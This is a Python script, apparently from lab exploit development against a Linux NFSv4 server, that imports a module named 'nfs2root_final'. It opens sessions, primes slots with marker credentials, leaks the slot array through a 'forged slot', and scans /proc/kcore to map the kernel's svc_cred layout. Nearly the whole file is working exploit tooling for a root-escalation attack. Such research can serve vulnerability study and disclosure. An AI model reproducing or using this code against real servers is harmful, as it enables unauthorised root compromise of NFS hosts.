#!/usr/bin/env python3
"""scan_sentinel.py -- lab probe: locate the primed slot array and group_infos
in the direct map, while the session is still alive.

Primes every slot with uid=0x11111111 / gids 0x22222200+k, leaks the slot
array through the forged slot, then scans /proc/kcore for the two unique
markers.  Prints context so the real svc_cred layout can be read directly
from the live slot.

usage: sudo python3 scan_sentinel.py [host] [port]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402

UID = 0x11111111
GIDS = [0x22222200 + k for k in range(14)]


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nf = F.NFS(host, port)
    owner = b"scan-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    st, ops = F.walk(r)
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 42)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    print("[*] session %s" % sid.hex())
    F.CRED[0] = (UID, GIDS, b"scan")
    for i in range(42):
        nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    print("[*] primed; session still referenced by nf")

    kc = KCore()
    uid_marker = struct.pack("<I", UID)
    gid_marker = struct.pack("<I", GIDS[0])
    # Only the direct map is trustworthy in /proc/kcore here; higher
    # segments (vmemmap) have synthesized file offsets that read garbage.
    segs = [s for s in kc.segs if s[0] < 0xffffa00000000000]
    n_uid = n_gid = 0
    chunk = 1 << 25
    for lo, hi, off in segs:
        print("[*] scanning %#x-%#x (%.2f GiB)" % (lo, hi, (hi - lo) / 2**30))
        addr = lo
        while addr < hi:
            n = min(chunk, hi - addr)
            kc.f.seek(off + (addr - lo))
            try:
                data = kc.f.read(n)
            except OSError as e:
                print("    read error at %#x: %s" % (addr, e))
                addr += n
                continue
            pos = 0
            while n_uid < 30:
                i = data.find(uid_marker, pos)
                if i < 0:
                    break
                va = addr + i
                ctx = data[max(0, i - 8):i + 72]
                print("[uid] %#x  %s" % (va, " ".join("%02x" % c for c in ctx)))
                n_uid += 1
                pos = i + 1
            pos = 0
            while n_gid < 30:
                i = data.find(gid_marker, pos)
                if i < 0:
                    break
                va = addr + i
                print("[gid] %#x  %s" % (va, " ".join("%02x" % c for c in data[max(0, i - 8):i + 40])))
                n_gid += 1
                pos = i + 1
            addr += n
    print("[*] uid hits=%d gid hits=%d" % (n_uid, n_gid))
    return 0


if __name__ == "__main__":
    sys.exit(main())
